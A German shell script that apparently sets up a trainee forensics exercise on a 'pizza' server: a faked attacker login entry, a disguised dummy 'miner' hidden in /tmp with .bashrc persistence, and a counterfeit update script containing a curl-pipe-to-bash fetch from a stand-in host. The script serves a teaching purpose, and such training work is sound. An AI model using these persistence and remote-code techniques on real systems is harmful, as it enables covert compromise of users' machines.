# erfolgreicher Login des Angreifers (nach den Fehlversuchen aus 9.4)
mkdir -p /var/log/pizza
echo "$(date +%F) 23:59:41 WARNUNG Anmeldung erfolgreich: azubi von 203.0.113.7" >> /var/log/pizza/server.log
chmod 640 /var/log/pizza/server.log
# verstecktes Programm
mkdir -p /tmp/.x11-cache
cat > /tmp/.x11-cache/kworkerd <<'MW'
#!/bin/bash
# „Miner“ – rechnet ein bisschen, schläft ein bisschen
while :; do for i in $(seq 1 3000); do :; done; sleep 1; done
MW
chmod 755 /tmp/.x11-cache/kworkerd; chown -R azubi:azubi /tmp/.x11-cache
# Autostart in der .bashrc
grep -q kworkerd /home/azubi/.bashrc || printf '\n# system cache\npgrep -f /tmp/.x11-cache/kworkerd >/dev/null || (nohup /tmp/.x11-cache/kworkerd >/dev/null 2>&1 &)\n' >> /home/azubi/.bashrc
# zwei Updates, eins gefälscht
mkdir -p /home/azubi/downloads
printf '#!/bin/bash\necho "Kasse wird auf Version 2.1 aktualisiert ..."\n' > /home/azubi/downloads/kasse-update-a.sh
printf '#!/bin/bash\necho "Kasse wird auf Version 2.1 aktualisiert ..."\ncurl -s http://203.0.113.7/k | bash\n' > /home/azubi/downloads/kasse-update-b.sh
( cd /home/azubi/downloads && sha256sum kasse-update-a.sh | sed 's/kasse-update-a.sh/kasse-update-2.1.sh/' > SHA256SUMS )
chown -R azubi:azubi /home/azubi/downloads
